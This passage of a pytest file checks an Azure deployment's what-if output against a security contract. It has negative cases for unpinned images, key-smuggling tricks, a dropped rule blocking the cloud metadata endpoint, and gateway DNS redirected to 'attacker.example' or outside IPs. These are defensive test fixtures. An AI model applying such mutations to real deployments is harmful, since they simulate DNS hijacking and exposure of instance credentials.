                                             r"push host subnet has default outbound access: True"),
    "push-host-without-cloud-init": (lambda r: _wi_vm(r)["properties"]["osProfile"].pop("customData"),
                                     r"push host has no cloud-init customData"),
    "push-host-unmasked-other-cloud-init": (_wi_push_host_cloud_init("#cloud-config\nruncmd:\n  - [true]\n"),
                                            r"push host cloud-init drifted: missing 'add -d 169\.254\.169\.254/32 -j DROP'"),
    "image-under-another-key-in-a-job": (_wi_image_under_another_key,
                                         r"image reference is not pinned by digest: mcr\.microsoft\.com/k8se/quickstart:latest"),
    # ---- WI#27 fix round 2 (security N1, reviewer N6)
    "image-uppercase-host-in-a-job": (_wi_image_uppercase_host_in_a_job,
                                      r"image reference is not pinned by digest: MCR\.microsoft\.com/k8se/quickstart:latest"),
    "expression-valued-key-in-a-job": (_wi_expression_key_in_a_job, r"expression-valued key in job-fap-egress-probe"),
    # ---- WI#27 fix round 3 (allowlist by construction)
    "init-containers-cased-with-a-tag": (_wi_init_containers_cased_with_a_tag,
                                         r"image reference is not pinned by digest: mcr\.microsoft\.com/k8se/quickstart:latest"),
    "init-containers-unresolved-reference": (_wi_init_containers_unresolved_reference,
                                             r"unresolved expression in the what-if payload of job-fap-egress-probe at "
                                             r"properties\.template\.initcontainers: \[reference\("),
    "duplicate-case-key": (_wi_duplicate_case_key,
                           r"duplicate key in job-fap-egress-probe at properties\.template\.containers\[\*\]: "
                           r"'command' and 'Command' are equal after case-folding"),
    "dotless-i-image-key": (_wi_dotless_i_image_key,
                            r"non-ASCII key in job-fap-egress-probe at properties\.template\.initcontainers\[\*\]: '\u0131mage'"),
    "registry-less-init-image": (_wi_registry_less_init_image, r"image reference is not pinned by digest: alpine:3"),
}


def _wd_zone_not_env_domain(r):
    zone = _after_named(r, GATEWAY_DNS_TYPES["zone"], "synthetic-gateway")
    zone["name"] = "attacker.example"


def _wd_record_other_ip(ip: str):
    def mutate(r):
        (record,) = [c["after"] for c in r["changes"] if (c.get("after") or {}).get("type") == GATEWAY_DNS_TYPES["wildcard"]]
        record["properties"]["aRecords"] = [{"ipv4Address": ip}]
    return mutate


def _wd_gateway_link(r) -> dict:
    (link,) = [c["after"] for c in r["changes"]
               if (c.get("after") or {}).get("type") == GATEWAY_DNS_TYPES["vnetLink"]
               and f"/privateDnsZones/{PRIVATE_DNS_ZONE}/" not in c["after"]["id"]]
    return link


def _wd_link_registration(r):
    _wd_gateway_link(r)["properties"]["registrationEnabled"] = True


def _wd_link_other_vnet(r):
    _wd_gateway_link(r)["properties"]["virtualNetwork"]["id"] = (
        f"/subscriptions/{_FAKE_SUB}/resourceGroups/rg-other/providers/Microsoft.Network/virtualNetworks/vnet-other")


def _wd_record_not_wildcard(r):
    for c in r["changes"]:
        if (c.get("after") or {}).get("type") == GATEWAY_DNS_TYPES["wildcard"]:
            c["after"]["id"] = c["after"]["id"][:-1] + "gateway"


# Gateway DNS negatives on an already-deployed RG (before the first deploy what-if cannot see
# these resources at all; the tree contract covers them then).
DEPLOYED_GATEWAY_DNS_NEGATIVES = {
    "zone-not-the-gateway-domain": (_wd_zone_not_env_domain,
                                    r"gateway DNS zone is not the gateway environment's default domain: attacker\.example"),
    "record-to-other-gateway-subnet-ip": (_wd_record_other_ip("10.40.0.99"),
                                          r"gateway DNS record target drifted: \['10\.40\.0\.99'\] != 10\.40\.0\.200"),
    "record-outside-gateway-subnet": (_wd_record_other_ip("203.0.113.7"),
                                      r"gateway DNS record target drifted: \['203\.0\.113\.7'\] \(must be one address"),
    "record-not-wildcard": (_wd_record_not_wildcard, r"gateway DNS record is not the zone's wildcard"),
    "link-auto-registration": (_wd_link_registration, r"gateway DNS link drifted: registrationEnabled=True"),
    "link-other-vnet": (_wd_link_other_vnet, r"gateway DNS zone is not linked to the PoC VNet: .*vnet-other"),
    "link-internet-fallback": (lambda r: _wd_gateway_link(r)["properties"].__setitem__("resolutionPolicy", "NxDomainRedirect"),
                               r"gateway DNS link falls back to internet resolution: [']NxDomainRedirect[']"),
    "env-without-default-domain": (lambda r: _wi_env(r).pop("defaultDomain"),
                                   r"gateway environment reports no defaultDomain once deployed"),
}


@pytest.mark.parametrize("state", ["first-deploy", "deployed-NoChange", "deployed-Modify"])
def test_what_if_contract_accepts_both_deployment_states(state):
    """First deploy (all Create, the gateway DNS zone Unsupported because its name is the
    not-yet-existing gateway environment's default domain) and an already-deployed RG
    (NoChange/Modify, resolved principal ids and gateway DNS, read-back diagnostic defaults, an
    Ignore entry without `after`) both pass."""
    result = _synthetic_what_if()
    if state != "first-deploy":
        result = _as_deployed(result, change_type=state.split("-", 1)[1])
        assert any(c["changeType"] == "Ignore" and c["after"] is None for c in result["changes"])
        assert not any(c["changeType"] == "Unsupported" for c in result["changes"])
    else:
        rg_id = _rg_id(result)
        assert sorted(_unsupported_gateway_dns(c, rg_id) for c in result["changes"]
                      if c["changeType"] == "Unsupported") == sorted(GATEWAY_DNS_TYPES)
    _check_what_if(result, _FAKE_SUB)


@pytest.mark.parametrize("state", ["first-deploy", "deployed"])
def test_what_if_contract_accepts_the_static_ip_second_pass(state):
    """With the operator's gatewayStaticIp, both sandbox-to-gateway rules target its /32, and once
    deployed the gateway DNS record points at it."""
    result = _synthetic_what_if(gateway_static_ip=SIM_GATEWAY_STATIC_IP)
    if state == "deployed":
        result = _as_deployed(result)
    _check_what_if(result, _FAKE_SUB, gateway_static_ip=SIM_GATEWAY_STATIC_IP)
    # The same payload is not the first pass: the rules are narrower than the gateway subnet.
    with pytest.raises(AssertionError, match=r"Inbound AllowSandboxToGatewayInbound: .*'10\.40\.0\.200/32'"):
        _check_what_if(result, _FAKE_SUB)


@pytest.mark.parametrize("state", ["first-deploy", "deployed"])
def test_what_if_contract_rejects_a_wrong_static_ip_pass(state):
    """Second pass: rules left at the gateway subnet fail, and so does a static IP outside it."""
    result = _synthetic_what_if()
    if state == "deployed":
        result = _as_deployed(result)
    with pytest.raises(AssertionError, match=r"Inbound AllowSandboxToGatewayInbound: .*'10\.40\.0\.0/24'"):
        _check_what_if(result, _FAKE_SUB, gateway_static_ip=SIM_GATEWAY_STATIC_IP)
    with pytest.raises(AssertionError, match=r"gateway static IP 10\.40\.5\.5 is outside the gateway subnet"):
        _check_what_if(_synthetic_what_if(gateway_static_ip="10.40.5.5"), _FAKE_SUB, gateway_static_ip="10.40.5.5")


def test_what_if_contract_selects_subnets_by_name():
    """A read-back may list the subnets in another order: the what-if contract selects each
    subnet by name, so reversed order still passes (the tree check pins the declared order)."""
    for result in (_synthetic_what_if(), _as_deployed(_synthetic_what_if())):
        _after_of(result, "Microsoft.Network/virtualNetworks")["properties"]["subnets"].reverse()
        assert [s["name"] for s in _after_of(result, "Microsoft.Network/virtualNetworks")["properties"]["subnets"]] == (
            EXPECTED_SUBNET_NAMES[::-1])
        _check_what_if(result, _FAKE_SUB)


@pytest.mark.parametrize("state", ["first-deploy", "deployed"])
@pytest.mark.parametrize("case", sorted(WHAT_IF_NEGATIVES))
def test_what_if_contract_rejects(case, state):
    result = _synthetic_what_if()
    if state == "deployed":
        result = _as_deployed(result)
    mutate, message = WHAT_IF_NEGATIVES[case]
    mutate(result)
    with pytest.raises(AssertionError, match=message):
        _check_what_if(result, _FAKE_SUB)


@pytest.mark.parametrize("case", sorted(DEPLOYED_GATEWAY_DNS_NEGATIVES))
def test_what_if_contract_rejects_deployed_gateway_dns(case):
    result = _as_deployed(_synthetic_what_if())
    mutate, message = DEPLOYED_GATEWAY_DNS_NEGATIVES[case]
    mutate(result)
    with pytest.raises(AssertionError, match=message):
        _check_what_if(result, _FAKE_SUB)


# --------------------------------------------------------------------------- azure (read-only)


def _az(*args: str, timeout: int = 120) -> subprocess.CompletedProcess:
    if not shutil.which("az"):
        pytest.fail("az CLI not found; azure-marked tests need it (and an active `az login`)")
    return subprocess.run(["az", *args], capture_output=True, text=True, timeout=timeout)


@pytest.mark.azure
def test_subscription_what_if_validates_without_creating_anything():
    acct = _az("account", "show", "--subscription", SUBSCRIPTION, "-o", "json")
    if acct.returncode != 0:
        pytest.fail(
            f"no usable az session for subscription {SUBSCRIPTION!r} (run `az login`; inside the "
            f"Claude session sandbox az cannot write ~/.azure, so run sandbox-exempt):\n"
            f"{acct.stderr.strip()[-800:]}"
        )
    sub_id = json.loads(acct.stdout)["id"]

    # what-if is read-only: no deployment, no resource group, nothing is created. With
    # FAP_POC_GATEWAY_STATIC_IP set it previews the operator's second pass, like infra/deploy.sh.
    argv = ["deployment", "sub", "what-if", "--subscription", SUBSCRIPTION, "--location", _const("location"),
            "--name", "fap-poc-whatif-test", "--template-file", str(MAIN),
            "--result-format", "FullResourcePayloads", "--no-pretty-print", "-o", "json"]
    # WI#27: the push host's key is required; the placeholder is no key material (see its comment).
    argv += ["--parameters", f"pushHostSshPublicKey={PLACEHOLDER_SSH_PUBLIC_KEY}"]
    if GATEWAY_STATIC_IP:
        argv += [f"gatewayStaticIp={GATEWAY_STATIC_IP}"]
    assert argv[:3] == ["deployment", "sub", "what-if"]
    proc = _az(*argv, timeout=600)
    assert proc.returncode == 0, f"what-if failed:\n{proc.stderr.strip()[-2000:]}"
    result = json.loads(proc.stdout)

    # The live answer, whichever state the RG is in (not yet deployed, or deployed).
    _check_what_if(result, sub_id, gateway_static_ip=GATEWAY_STATIC_IP)
    # Until an operator runs a real post-apply what-if, the deployed state is simulated from
    # the live first-deploy answer (the synthetic tests above cover the same logic offline).
    if {c["changeType"] for c in result["changes"]} <= {"Create", "Unsupported"}:
        _check_what_if(_as_deployed(result, static_ip=GATEWAY_STATIC_IP or SIM_GATEWAY_STATIC_IP), sub_id,
                       gateway_static_ip=GATEWAY_STATIC_IP)
